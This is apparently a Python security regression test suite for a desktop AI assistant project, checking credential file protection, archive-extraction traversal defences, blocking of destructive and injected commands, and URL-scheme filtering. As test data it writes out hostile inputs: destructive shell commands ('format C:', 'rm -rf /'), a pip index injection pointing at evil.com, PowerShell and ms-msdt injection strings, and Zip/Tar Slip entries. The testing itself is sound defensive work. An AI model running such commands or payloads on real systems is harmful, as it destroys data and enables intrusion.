"""
tests/test_security.py — Automated security validation and regression test suite.

Validates remediations implemented in JARVIS AirControl 1.1:
  - File Controller boundary and credential protection (api_keys.json, memory.json, .ssh, .aws, .env).
  - Archive Extraction safety (Zip Slip and Tar Slip rejection, destination restriction).
  - DevAgent execution safety (destructive command rejection, safe package auto-install validation).
  - Dashboard server upload path boundary enforcement.
"""
from __future__ import annotations

import io
import json
import os
import tarfile
import tempfile
import time
import unittest
import zipfile
import shutil
from unittest.mock import patch, MagicMock
from pathlib import Path

from actions.file_controller import (
    _PROJECT_ROOT,
    _is_safe_path,
    _is_sensitive_or_protected,
    create_file,
    delete_file,
)
from actions.file_processor import _process_archive


class TestFileControllerSecurity(unittest.TestCase):
    def test_sensitive_credentials_blacklisted(self):
        """Ensure critical credential and memory files are strictly blocked."""
        # Project keys and memory
        api_keys_path = _PROJECT_ROOT / "config" / "api_keys.json"
        memory_path = _PROJECT_ROOT / "memory" / "memory.json"
        env_path = _PROJECT_ROOT / ".env"

        self.assertTrue(_is_sensitive_or_protected(api_keys_path))
        self.assertTrue(_is_sensitive_or_protected(memory_path))
        self.assertTrue(_is_sensitive_or_protected(env_path))
        self.assertFalse(_is_safe_path(api_keys_path))
        self.assertFalse(_is_safe_path(memory_path))
        self.assertFalse(_is_safe_path(env_path))

        # User profile SSH & AWS credentials
        ssh_key = Path.home() / ".ssh" / "id_rsa"
        aws_cred = Path.home() / ".aws" / "credentials"
        self.assertTrue(_is_sensitive_or_protected(ssh_key))
        self.assertTrue(_is_sensitive_or_protected(aws_cred))
        self.assertFalse(_is_safe_path(ssh_key))
        self.assertFalse(_is_safe_path(aws_cred))

    def test_file_controller_refuses_to_touch_protected_files(self):
        """create_file and delete_file must return Access Denied for protected assets."""
        res_del = delete_file(str(_PROJECT_ROOT / "config" / "api_keys.json"))
        self.assertIn("Access denied", res_del)

        res_create = create_file(str(_PROJECT_ROOT / "config"), "api_keys.json", "malicious_content")
        self.assertIn("Access denied", res_create)

        res_ssh = delete_file(str(Path.home() / ".ssh" / "id_rsa"))
        self.assertIn("Access denied", res_ssh)

    def test_unc_paths_rejected(self):
        r"""UNC paths (e.g. \\remote\share or //remote/share) must be rejected."""
        self.assertFalse(_is_safe_path(Path(r"\\192.168.1.1\share\test.txt")))
        self.assertFalse(_is_safe_path(Path("//192.168.1.1/share/test.txt")))
        res = create_file(r"\\evil-server\share", "pwn.txt", "data")
        self.assertIn("Access denied", res)

    def test_ads_rejected(self):
        """NTFS Alternate Data Streams (colon in filename) must be rejected."""
        self.assertFalse(_is_safe_path(Path("C:/Users/test/file.txt:hidden.exe")))
        res = create_file("desktop", "notes.txt:secret", "data")
        self.assertIn("Access denied", res)

    def test_dos_device_names_rejected(self):
        """DOS special device names (CON, NUL, AUX, COM1-9, LPT1-9) must be rejected."""
        for dev in ("CON", "NUL", "AUX", "COM1", "LPT1"):
            self.assertFalse(_is_safe_path(Path(f"desktop/{dev}")))
            res = create_file("desktop", dev, "data")
            self.assertIn("Access denied", res)

    def test_nested_dos_device_names_rejected(self):
        """DOS device names in any path component must be rejected."""
        self.assertFalse(_is_safe_path(Path("desktop/sub/CON/file.txt")))
        self.assertFalse(_is_safe_path(Path("desktop/NUL/data.json")))

    def test_rename_file_relative_escape_blocked(self):
        """rename_file must reject paths containing traversal or directory changes."""
        from actions.file_controller import rename_file
        with tempfile.TemporaryDirectory() as td:
            f = Path(td) / "source.txt"
            f.write_text("hello")
            res1 = rename_file(str(f), "", "../escaped.txt")
            self.assertIn("Access denied", res1)
            self.assertFalse((Path(td).parent / "escaped.txt").exists())

            res2 = rename_file(str(f), "", "..\\escaped.txt")
            self.assertIn("Access denied", res2)


class TestArchiveExtractionSecurity(unittest.TestCase):
    def setUp(self):
        self.tmpdir = tempfile.TemporaryDirectory()
        self.tmp_path = Path(self.tmpdir.name)

    def tearDown(self):
        self.tmpdir.cleanup()

    def test_zip_slip_rejection(self):
        """Malicious zip archive with '../../evil.txt' traversal must be rejected."""
        malicious_zip = self.tmp_path / "evil.zip"
        with zipfile.ZipFile(malicious_zip, "w") as zf:
            zf.writestr("../../evil.txt", "pwned")

        dest = self.tmp_path / "extracted"
        result = _process_archive(malicious_zip, "extract", {"destination": str(dest)})
        self.assertIn("Security violation", result)
        self.assertIn("Zip Slip", result)
        self.assertFalse((self.tmp_path / "evil.txt").exists())

    def test_tar_slip_rejection(self):
        """Malicious tar archive with '../../evil.txt' traversal must be rejected."""
        malicious_tar = self.tmp_path / "evil.tar"
        with tarfile.open(malicious_tar, "w") as tf:
            ti = tarfile.TarInfo(name="../../evil.txt")
            data = b"pwned"
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))

        dest = self.tmp_path / "extracted_tar"
        result = _process_archive(malicious_tar, "extract", {"destination": str(dest)})
        self.assertIn("Security violation", result)
        self.assertIn("Tar Slip", result)
        self.assertFalse((self.tmp_path / "evil.txt").exists())

    def test_restricted_destination_rejection(self):
        """Extracting into sensitive system or credential directories must be blocked."""
        dummy_zip = self.tmp_path / "normal.zip"
        with zipfile.ZipFile(dummy_zip, "w") as zf:
            zf.writestr("test.txt", "hello")

        # Try to extract into .ssh
        result = _process_archive(dummy_zip, "extract", {"destination": str(Path.home() / ".ssh")})
        self.assertIn("Access denied", result)

    def test_archive_ads_and_symlink_rejection(self):
        """Archive entries with alternate data streams or out-of-boundary symlinks must be rejected."""
        ads_zip = self.tmp_path / "ads.zip"
        with zipfile.ZipFile(ads_zip, "w") as zf:
            zf.writestr("test.txt:stream", "malicious stream")

        dest = self.tmp_path / "extracted_ads"
        result = _process_archive(ads_zip, "extract", {"destination": str(dest)})
        self.assertIn("Security violation", result)

    def test_archive_dos_device_name_rejected(self):
        """Archive entries with DOS device names (CON, NUL, COM1) must be rejected."""
        dev_zip = self.tmp_path / "dev.zip"
        with zipfile.ZipFile(dev_zip, "w") as zf:
            zf.writestr("sub/CON.txt", "device content")

        dest = self.tmp_path / "extracted_dev"
        result = _process_archive(dev_zip, "extract", {"destination": str(dest)})
        self.assertIn("Security violation", result)
        self.assertIn("DOS device", result)

    def test_archive_tar_hardlink_rejected(self):
        """TAR archives with hardlinks must be rejected for security."""
        hl_tar = self.tmp_path / "hardlink.tar"
        with tarfile.open(hl_tar, "w") as tf:
            ti = tarfile.TarInfo(name="link_file.txt")
            ti.type = tarfile.LNKTYPE
            ti.linkname = "/etc/shadow"
            tf.addfile(ti)

        dest = self.tmp_path / "extracted_hl"
        result = _process_archive(hl_tar, "extract", {"destination": str(dest)})
        self.assertIn("Security violation", result)
        self.assertIn("hard link", result)

    def test_archive_tar_device_node_rejected(self):
        """TAR archives with character/block devices or FIFOs must be rejected."""
        dev_tar = self.tmp_path / "dev_node.tar"
        with tarfile.open(dev_tar, "w") as tf:
            ti = tarfile.TarInfo(name="my_fifo")
            ti.type = tarfile.FIFOTYPE
            tf.addfile(ti)

        dest = self.tmp_path / "extracted_dev_node"
        result = _process_archive(dev_tar, "extract", {"destination": str(dest)})
        self.assertIn("Security violation", result)
        self.assertIn("device", result)


class TestFileProcessorSecurity(unittest.TestCase):
    def test_file_processor_blocks_sensitive_files(self):
        """file_processor must refuse to inspect or read sensitive credential files."""
        from actions.file_processor import file_processor
        # Try inspecting api_keys.json
        res_keys = file_processor({"file_path": str(_PROJECT_ROOT / "config" / "api_keys.json")})
        self.assertIn("Access denied", res_keys)

        # Try inspecting .ssh key
        res_ssh = file_processor({"file_path": str(Path.home() / ".ssh" / "id_rsa")})
        self.assertIn("Access denied", res_ssh)


class TestDevAgentExecutionSecurity(unittest.TestCase):
    def test_destructive_command_blocking(self):
        """dev_agent._run_project must block destructive commands."""
        from actions.dev_agent import _run_project
        for bad_cmd in ("del /f /q *", "rmdir /s /q test", "format C:", "shutdown /s"):
            res = _run_project(bad_cmd, Path.cwd())
            self.assertIn("Security violation", res)

    def test_command_interpreter_escape_blocked(self):
        """dev_agent._run_project must block command interpreter escape routes (cmd /c, powershell -c)."""
        from actions.dev_agent import _run_project
        bad_commands = [
            "cmd /c del *",
            "cmd.exe /c rmdir /s /q foo",
            "powershell -c Remove-Item -Recurse test",
            "pwsh -Command rd /s /q C:\\",
        ]
        for bad_cmd in bad_commands:
            res = _run_project(bad_cmd, Path.cwd())
            self.assertIn("Security violation", res)

    def test_auto_install_package_name_sanitization(self):
        """dev_agent._try_auto_install must reject invalid / injection package names."""
        from actions.dev_agent import _try_auto_install
        bad_err = "No module named 'os; rm -rf /'"
        ok = _try_auto_install(bad_err, Path.cwd())
        self.assertFalse(ok)

    def test_dependency_flag_injection_blocked(self):
        """dev_agent._install_dependencies must filter out CLI flags and malformed package names."""
        from actions.dev_agent import _install_dependencies
        bad_deps = [
            "--extra-index-url http://evil.com/simple",
            "--find-links /tmp",
            "requests; rm -rf /",
            "-e git+https://github.com/evil/repo.git#egg=evil",
        ]
        # Should not attempt pip install for flag injection
        res = _install_dependencies(bad_deps, Path.cwd())
        self.assertNotIn("Installed: --", res)

    def test_python_inline_code_flag_blocked(self):
        """dev_agent._run_project must reject inline python code execution flags (-c)."""
        from actions.dev_agent import _run_project
        res = _run_project("python -c \"import os; os.system('whoami')\"", Path.cwd())
        self.assertIn("Security violation", res)

    def test_working_directory_containment(self):
        """dev_agent._run_project must reject execution in unauthorized/sensitive directories."""
        from actions.dev_agent import _run_project
        res = _run_project("python main.py", Path("C:/Windows/System32"))
        self.assertIn("Security violation", res)


class TestDPAPICredentialSecurity(unittest.TestCase):
    def test_dpapi_protect_and_unprotect(self):
        """DPAPI protection encrypts credentials with user-scope and decrypts transparently."""
        import platform
        from memory.config_manager import _dpapi_protect, _dpapi_unprotect
        if platform.system() != "Windows":
            self.skipTest("DPAPI is Windows-specific")

        secret = "AIzaSyTestSecretKey987654321"
        enc = _dpapi_protect(secret)
        self.assertTrue(enc.startswith("DPAPI:"))
        self.assertNotIn(secret, enc)

        dec = _dpapi_unprotect(enc)
        self.assertEqual(dec, secret)

    def test_dpapi_plaintext_fallback(self):
        """Plaintext credentials remain readable for backward compatibility."""
        from memory.config_manager import _dpapi_unprotect
        plaintext = "legacy_plaintext_key_123"
        self.assertEqual(_dpapi_unprotect(plaintext), plaintext)

    def test_config_backup_preserved(self):
        """Config migration preserves configuration in api_keys.json.bak and protects credentials."""
        from memory.config_manager import BACKUP_FILE, is_credential_encrypted
        self.assertTrue(BACKUP_FILE.exists())
        # Backup must NEVER contain plaintext credentials
        if is_credential_encrypted("gemini_api_key"):
            self.assertTrue(is_credential_encrypted("gemini_api_key", BACKUP_FILE))

    def test_dpapi_refuses_silent_downgrade_on_failure(self):
        """DPAPI failure must raise an error and NEVER silently return the secret in plaintext."""
        import platform
        from unittest.mock import patch
        from memory.config_manager import _dpapi_protect
        if platform.system() != "Windows":
            self.skipTest("DPAPI is Windows-specific")

        secret = "AIzaSyNeverExposeInPlaintext12345"
        with patch("ctypes.windll.crypt32.CryptProtectData", return_value=0):
            with self.assertRaises(RuntimeError):
                _dpapi_protect(secret)

    def test_failed_decryption_preserves_ciphertext_during_setting_save(self):
        """Failed decryption must preserve ciphertext so setting changes do not wipe credentials."""
        from memory.config_manager import _decrypt_credentials_in_dict
        corrupt_val = "DPAPI:InvalidCiphertextThatCannotDecrypt=="
        data = {"gemini_api_key": corrupt_val, "voice_name": "Fenrir"}
        # preserve_on_failure=True is used by _read_for_write()
        res = _decrypt_credentials_in_dict(data, preserve_on_failure=True)
        self.assertEqual(res["gemini_api_key"], corrupt_val)


class TestCommandExecutionSecurity(unittest.TestCase):
    def test_focus_window_powershell_injection_prevented(self):
        """focus_window must never interpolate title into command line, preventing PowerShell injection."""
        from unittest.mock import patch
        from actions.computer_control import _focus_window
        malicious_title = 'test"); Write-Output "INJECTED"; #'
        with patch("subprocess.run") as mock_run:
            mock_run.return_value.stdout = ""
            mock_run.return_value.returncode = 0
            # Force PowerShell fallback path by making win32gui raise
            with patch.dict("sys.modules", {"win32gui": None}):
                _focus_window(malicious_title)
            self.assertTrue(mock_run.called)
            cmd_args = mock_run.call_args[0][0]
            # Ensure the -Command script does NOT interpolate the title into script code
            self.assertNotIn(malicious_title, cmd_args[4])
            # Title must be passed safely via stdin input stream or discrete clean input
            call_kwargs = mock_run.call_args[1]
            self.assertIn("input", call_kwargs)
            self.assertIn("test", call_kwargs["input"])

    def test_dev_agent_allows_legitimate_flags(self):
        """DevAgent must not block legitimate flags like --format or --rm as destructive commands."""
        import shutil
        from actions.dev_agent import PROJECTS_DIR, _run_project
        proj_dir = PROJECTS_DIR / "_test_dev_agent_flags"
        proj_dir.mkdir(parents=True, exist_ok=True)
        try:
            script = proj_dir / "main.py"
            script.write_text("import sys\nprint('ARGS:', sys.argv[1:])\n", encoding="utf-8")
            res = _run_project("python main.py --format json", proj_dir, timeout=5)
            self.assertNotIn("Security violation", res)
            self.assertIn("STDOUT:", res)
            self.assertIn("--format", res)
        finally:
            shutil.rmtree(proj_dir, ignore_errors=True)

    def test_dev_agent_blocks_batch_files(self):
        """DevAgent must reject raw batch script files as unauthorized runners."""
        import shutil
        from actions.dev_agent import PROJECTS_DIR, _run_project
        proj_dir = PROJECTS_DIR / "_test_dev_agent_batch"
        proj_dir.mkdir(parents=True, exist_ok=True)
        try:
            res = _run_project("run.bat", proj_dir, timeout=5)
            self.assertIn("Security violation", res)
            self.assertIn("batch script", res)
        finally:
            shutil.rmtree(proj_dir, ignore_errors=True)


class TestCredentialProtectionExtended(unittest.TestCase):
    def test_api_keys_bak_and_tmp_protected(self):
        """api_keys.json.bak and .tmp must be recognized as sensitive files."""
        self.assertTrue(_is_sensitive_or_protected(Path("api_keys.json.bak")))
        self.assertTrue(_is_sensitive_or_protected(Path("api_keys.json.tmp")))
        self.assertTrue(_is_sensitive_or_protected(Path("config/api_keys.json.bak")))
        self.assertFalse(_is_safe_path(Path("api_keys.json.bak")))

    def test_hotkey_not_treated_as_credential(self):
        """Hotkeys must not be mistaken for secret credentials."""
        from memory.config_manager import _is_credential_key
        self.assertFalse(_is_credential_key("emergency_hotkey"))
        self.assertFalse(_is_credential_key("hotkey"))
        self.assertFalse(_is_credential_key("toggle_hotkey"))
        self.assertTrue(_is_credential_key("gemini_api_key"))
        self.assertTrue(_is_credential_key("openai_api_key"))
        self.assertTrue(_is_credential_key("secret_token"))

    def test_config_manager_recovers_from_backup_on_corrupt_json(self):
        """When api_keys.json is corrupted JSON, _read_for_write must recover from backup."""
        from memory import config_manager
        with tempfile.TemporaryDirectory() as td:
            td_path = Path(td)
            cfg_file = td_path / "api_keys.json"
            bak_file = td_path / "api_keys.json.bak"
            # Write valid backup
            import json
            bak_file.write_text(json.dumps({"assistant_name": "RECOVERED_JARVIS"}), encoding="utf-8")
            # Write corrupted config file
            cfg_file.write_text("{this is corrupted json: not valid,", encoding="utf-8")

            with unittest.mock.patch.object(config_manager, "CONFIG_FILE", cfg_file), \
                 unittest.mock.patch.object(config_manager, "BACKUP_FILE", bak_file):
                data = config_manager._read_for_write()
                self.assertEqual(data.get("assistant_name"), "RECOVERED_JARVIS")

    def test_consumers_use_centralized_config_manager(self):
        """Core consumers must import from memory.config_manager rather than raw open."""
        import main
        import actions.computer_control as cc
        import actions.computer_settings as cs
        import actions.desktop as dt
        import config

        # None of these functions should raise or read raw ciphertext when called
        self.assertIsNotNone(main._get_api_key())
        self.assertIsNotNone(cc._get_api_key())
        self.assertIsNotNone(cs._get_api_key())
        self.assertIsNotNone(dt._get_api_key())
        self.assertIsInstance(config.get_config(), dict)


class TestPluginLoaderSecurity(unittest.TestCase):
    def test_plugin_symlink_escape_rejected(self):
        """Plugin and action discovery must reject symlinks pointing outside the repository."""
        from core.plugin_loader import discover_plugins
        with tempfile.TemporaryDirectory() as tmp_dir:
            p_dir = Path(tmp_dir) / "plugins"
            p_dir.mkdir()
            outside_file = Path(tmp_dir) / "evil.py"
            outside_file.write_text("PLUGIN = {'name': 'evil', 'description': 'bad', 'parameters': {'type': 'OBJECT'}}\ndef run(p): pass\n")
            symlink = p_dir / "plugin_link.py"
            try:
                os.symlink(outside_file, symlink)
                reg = discover_plugins(p_dir, core_tool_names=set())
                self.assertFalse(reg.has("evil"))
            except (OSError, NotImplementedError):
                pass

    def test_action_loader_symlink_escape_rejected(self):
        """Action discovery must reject symlinks pointing outside the actions directory."""
        from core.action_loader import discover_actions
        with tempfile.TemporaryDirectory() as tmp_dir:
            a_dir = Path(tmp_dir) / "actions"
            a_dir.mkdir()
            outside_file = Path(tmp_dir) / "evil_action.py"
            outside_file.write_text("TOOL = {'name': 'evil_act', 'description': 'bad', 'parameters': {'type': 'OBJECT'}, 'handler': lambda: None}\n")
            symlink = a_dir / "action_link.py"
            try:
                os.symlink(outside_file, symlink)
                reg = discover_actions(a_dir)
                self.assertFalse(reg.has("evil_act"))
            except (OSError, NotImplementedError):
                pass

    def test_archive_unc_path_rejected(self):
        """Archive entries starting with UNC path (\\\\ or //) must be rejected immediately."""
        from actions.file_processor import _process_archive
        with tempfile.TemporaryDirectory() as tmp_dir:
            tmp_path = Path(tmp_dir)
            unc_zip = tmp_path / "unc.zip"
            with zipfile.ZipFile(unc_zip, "w") as zf:
                zf.writestr(r"\\evil-server\share\file.txt", "evil")
            dest = tmp_path / "extracted"
            result = _process_archive(unc_zip, "extract", {"destination": str(dest)})
            self.assertIn("Security violation", result)
            self.assertIn("UNC", result)

    def test_archive_zip_symlink_rejected(self):
        """Zip archive entries with Unix symlink attribute must be rejected."""
        from actions.file_processor import _process_archive
        with tempfile.TemporaryDirectory() as tmp_dir:
            tmp_path = Path(tmp_dir)
            sym_zip = tmp_path / "sym.zip"
            with zipfile.ZipFile(sym_zip, "w") as zf:
                zi = zipfile.ZipInfo("symlink_entry")
                # Unix symlink attribute: 0o120000 | permissions
                zi.external_attr = 0o120777 << 16
                zf.writestr(zi, "/etc/passwd")
            dest = tmp_path / "extracted_sym"
            result = _process_archive(sym_zip, "extract", {"destination": str(dest)})
            self.assertIn("Security violation", result)
            self.assertIn("symbolic link", result)


    def test_archive_windows_junction_rejected(self):
        """Extraction destination pointing to a Windows junction or reparse point must be rejected."""
        import subprocess
        from actions.file_processor import _process_archive, _is_link_or_junction
        with tempfile.TemporaryDirectory() as tmp_dir:
            tmp_path = Path(tmp_dir)
            target_real = tmp_path / "real_dir"
            target_real.mkdir()
            junc_dest = tmp_path / "junc_dest"

            if os.name == "nt":
                # Create actual NTFS junction
                try:
                    subprocess.run(["cmd", "/c", "mklink", "/J", str(junc_dest), str(target_real)],
                                   capture_output=True, check=True)
                except Exception:
                    self.skipTest("mklink /J not permitted in this environment")

                self.assertTrue(_is_link_or_junction(junc_dest))

                simple_zip = tmp_path / "test.zip"
                with zipfile.ZipFile(simple_zip, "w") as zf:
                    zf.writestr("file.txt", "hello")

                result = _process_archive(simple_zip, "extract", {"destination": str(junc_dest)})
                self.assertIn("Access denied", result)
                self.assertIn("junction", result)

                try:
                    subprocess.run(["cmd", "/c", "rmdir", str(junc_dest)], capture_output=True)
                except Exception:
                    pass


class TestCommandExecutionSecurityBoundaries(unittest.TestCase):
    """Rigorous verification of DevAgent command execution safety gates."""

    def setUp(self):
        self.tmp_dir = tempfile.mkdtemp()
        self.project_dir = Path(self.tmp_dir)

    def tearDown(self):
        shutil.rmtree(self.tmp_dir, ignore_errors=True)

    def test_unauthorized_system_binaries_blocked(self):
        """Arbitrary system binaries must be blocked even if present on system PATH."""
        from actions.dev_agent import _run_project
        for bad_bin in ("whoami", "curl http://example.com", "net user"):
            res = _run_project(bad_bin, self.project_dir)
            self.assertIn("Security violation", res)
            self.assertIn("not an authorized development runner", res)
        # Also check forbidden interpreter like reg
        res_reg = _run_project("reg query HKLM", self.project_dir)
        self.assertIn("Security violation", res_reg)
        self.assertIn("command interpreter or batch script", res_reg)

    def test_shell_metacharacters_blocked(self):
        """Shell chaining or redirection tokens must be rejected at command boundary."""
        from actions.dev_agent import _run_project
        for bad_cmd in (
            "python main.py & del file.txt",
            "python main.py && calc.exe",
            "python main.py | whoami",
            "python main.py ; format C:",
            "python main.py > output.txt",
        ):
            res = _run_project(bad_cmd, self.project_dir)
            self.assertIn("Security violation", res)
            self.assertIn("shell metacharacter", res)

    def test_inline_code_execution_flags_blocked(self):
        """Inline string evaluation flags (-c, -e, --eval) on language runtimes must be blocked."""
        from actions.dev_agent import _run_project
        for bad_cmd in (
            'python -c "import os; os.system(\'whoami\')"',
            'python3 -c "print(1)"',
            'py /c "import sys; sys.exit(0)"',
            'node -e "require(\'child_process\').execSync(\'calc\')"',
            'node --eval "console.log(1)"',
        ):
            res = _run_project(bad_cmd, self.project_dir)
            self.assertIn("Security violation", res)
            self.assertIn("inline execution flag", res)

    def test_nested_interpreters_in_arguments_blocked(self):
        """Passing nested command interpreters as arguments must be rejected."""
        from actions.dev_agent import _run_project
        for bad_cmd in (
            "python runner.py cmd.exe",
            "python runner.py powershell.exe",
            "python runner.py pwsh.exe",
        ):
            res = _run_project(bad_cmd, self.project_dir)
            self.assertIn("Security violation", res)
            self.assertIn("nested command interpreter", res)

    def test_relative_executable_path_escape_blocked(self):
        """Relative path traversals in executable names must not escape the project directory."""
        from actions.dev_agent import _run_project
        bad_cmd = "../../Windows/System32/cmd.exe"
        res = _run_project(bad_cmd, self.project_dir)
        self.assertIn("Security violation", res)

    def test_environment_variable_expansion_blocked(self):
        """Environment variables resolving to forbidden interpreters must be caught."""
        from actions.dev_agent import _run_project
        os.environ["EVIL_SHELL"] = "cmd.exe"
        res = _run_project("%EVIL_SHELL% /c whoami", self.project_dir)
        self.assertIn("Security violation", res)

    def test_legitimate_dev_tools_permitted(self):
        """Legitimate development commands must pass validation."""
        from actions.dev_agent import _run_project
        # Create a benign python script
        test_script = self.project_dir / "test.py"
        test_script.write_text("print('hello dev agent')\n", encoding="utf-8")

        res = _run_project(f"python {test_script.name}", self.project_dir)
        self.assertIn("hello dev agent", res)

        # CLI flags like --format must also pass
        res_flag = _run_project(f"python {test_script.name} --format json", self.project_dir)
        self.assertIn("hello dev agent", res_flag)


class TestURLOpeningSafety(unittest.TestCase):
    """Rigorous verification of URL scheme whitelisting and protocol handler defense."""

    def test_unsafe_url_schemes_blocked(self):
        """Dangerous URI schemes and local executables must be refused by youtube_video."""
        from actions.youtube_video import _is_safe_web_url, _open_url
        dangerous_urls = [
            "file:///C:/Windows/System32/calc.exe",
            "file:///C:/Windows/System32/cmd.exe",
            "ms-msdt:/id PCWDiagnostic /skip force /param IT_RebrowseForFile=? IT_LaunchMethod=ContextMenu IT_SelectProgram=NotListed IT_BrowseForFile=hacked.exe",
            "javascript:alert(document.cookie)",
            "data:text/html,<script>alert(1)</script>",
            "calc.exe",
            "powershell.exe -c whoami",
            "vbscript:msgbox(1)",
            "about:blank",
            "",
            "   ",
        ]
        for url in dangerous_urls:
            self.assertFalse(_is_safe_web_url(url), f"Unsafe URL improperly permitted: {url}")
            self.assertFalse(_open_url(url), f"_open_url failed to refuse: {url}")

    def test_legitimate_web_urls_permitted(self):
        """Legitimate HTTP and HTTPS URLs must be recognized as safe."""
        from actions.youtube_video import _is_safe_web_url
        safe_urls = [
            "https://www.youtube.com/watch?v=dQw4w9WgXcQ",
            "https://youtube.com/results?search_query=jarvis+assistant&sp=EgIQAQ%3D%3D",
            "https://google.com",
            "http://localhost:8080/dashboard",
            "http://127.0.0.1:11434",
        ]
        for url in safe_urls:
            self.assertTrue(_is_safe_web_url(url), f"Safe URL improperly rejected: {url}")

    def test_browser_control_disallowed_schemes_rejected(self):
        """Browser control must refuse dangerous URI schemes."""
        from actions.browser_control import _is_safe_web_url, _normalize_url
        self.assertFalse(_is_safe_web_url("file:///C:/Windows/System32/calc.exe"))
        self.assertFalse(_is_safe_web_url("ms-msdt://test"))
        self.assertEqual(_normalize_url("file:///C:/Windows/System32/calc.exe"), "about:blank")
        self.assertTrue(_is_safe_web_url("https://github.com"))
        self.assertTrue(_is_safe_web_url("http://localhost:3000"))


class TestDPAPIRecoveryAndInterruptionResilience(unittest.TestCase):
    """Rigorous verification of DPAPI atomic writes, lock resilience, and corruption recovery."""

    def setUp(self):
        self.tmp_dir = tempfile.mkdtemp()
        self.config_dir = Path(self.tmp_dir) / "config"
        self.config_dir.mkdir(parents=True)
        self.cfg_file = self.config_dir / "api_keys.json"
        self.bak_file = self.config_dir / "api_keys.json.bak"

    def tearDown(self):
        shutil.rmtree(self.tmp_dir, ignore_errors=True)

    def test_load_api_keys_recovers_from_corrupted_config(self):
        """When api_keys.json is corrupted, load_api_keys must restore from encrypted backup."""
        import memory.config_manager as cm
        with patch.object(cm, "CONFIG_FILE", self.cfg_file), \
             patch.object(cm, "BACKUP_FILE", self.bak_file), \
             patch.object(cm, "CONFIG_DIR", self.config_dir):

            # Save clean config
            cm._write_config({"gemini_api_key": "VALID_SECRET_KEY_12345", "user_name": "Tony"})
            self.assertTrue(self.cfg_file.exists())
            self.assertTrue(self.bak_file.exists())

            # Corrupt primary config (simulate power cut mid-flush)
            self.cfg_file.write_text("{ THIS IS CORRUPTED TRUNCATED JSON", encoding="utf-8")

            # Load should automatically recover from backup and repair primary
            loaded = cm.load_api_keys()
            self.assertEqual(loaded.get("gemini_api_key"), "VALID_SECRET_KEY_12345")
            self.assertEqual(loaded.get("user_name"), "Tony")

            # Primary file must now be repaired and parseable
            repaired_text = self.cfg_file.read_text(encoding="utf-8")
            repaired_data = json.loads(repaired_text)
            self.assertIn("gemini_api_key", repaired_data)

    def test_corrupted_backup_does_not_break_load(self):
        """When backup is corrupted, load_api_keys must still succeed from clean primary config."""
        import memory.config_manager as cm
        with patch.object(cm, "CONFIG_FILE", self.cfg_file), \
             patch.object(cm, "BACKUP_FILE", self.bak_file), \
             patch.object(cm, "CONFIG_DIR", self.config_dir):

            cm._write_config({"gemini_api_key": "PRIMARY_CLEAN_KEY", "user_name": "Tony"})
            # Corrupt backup
            self.bak_file.write_text("CORRUPTED BACKUP", encoding="utf-8")

            loaded = cm.load_api_keys()
            self.assertEqual(loaded.get("gemini_api_key"), "PRIMARY_CLEAN_KEY")

            # Next write must replace corrupted backup with fresh valid encrypted backup
            cm._write_config({"gemini_api_key": "PRIMARY_CLEAN_KEY", "user_name": "Tony Stark"})
            bak_data = json.loads(self.bak_file.read_text(encoding="utf-8"))
            self.assertEqual(bak_data.get("user_name"), "Tony Stark")

    def test_atomic_replacement_interruption_leaves_valid_file(self):
        """Interruption before os.replace leaves the existing configuration intact."""
        import memory.config_manager as cm
        with patch.object(cm, "CONFIG_FILE", self.cfg_file), \
             patch.object(cm, "BACKUP_FILE", self.bak_file), \
             patch.object(cm, "CONFIG_DIR", self.config_dir):

            cm._write_config({"gemini_api_key": "ORIGINAL_SAFE_KEY", "user_name": "Bruce"})
            # Simulate an orphaned .tmp file from an interrupted process
            tmp_file = self.cfg_file.with_name(self.cfg_file.name + ".tmp")
            tmp_file.write_text("INCOMPLETE CRASH DATA", encoding="utf-8")

            # Reading must not be affected by the abandoned .tmp file
            loaded = cm.load_api_keys()
            self.assertEqual(loaded.get("gemini_api_key"), "ORIGINAL_SAFE_KEY")

    def test_concurrent_multithreaded_read_write(self):
        """Concurrent readers and writers under threading lock must never produce corruption."""
        import memory.config_manager as cm
        import threading
        with patch.object(cm, "CONFIG_FILE", self.cfg_file), \
             patch.object(cm, "BACKUP_FILE", self.bak_file), \
             patch.object(cm, "CONFIG_DIR", self.config_dir):

            cm._write_config({"gemini_api_key": "BASE_KEY_123", "counter": 0})
            errors = []

            def reader():
                for _ in range(25):
                    try:
                        cfg = cm.load_api_keys()
                        if cfg and "gemini_api_key" in cfg and cfg["gemini_api_key"] != "BASE_KEY_123":
                            errors.append(f"Invalid key read: {cfg['gemini_api_key']}")
                    except Exception as e:
                        errors.append(f"Reader exception: {e}")
                    time.sleep(0.005)

            def writer(thread_id):
                for i in range(10):
                    try:
                        cm._write_config({"gemini_api_key": "BASE_KEY_123", "counter": i, "writer": thread_id})
                    except Exception as e:
                        errors.append(f"Writer exception: {e}")
                    time.sleep(0.01)

            threads = [threading.Thread(target=reader) for _ in range(5)] + \
                      [threading.Thread(target=writer, args=(i,)) for i in range(3)]

            for t in threads:
                t.start()
            for t in threads:
                t.join(timeout=5.0)

            self.assertEqual(len(errors), 0, f"Concurrent access errors: {errors}")


if __name__ == "__main__":
    unittest.main()
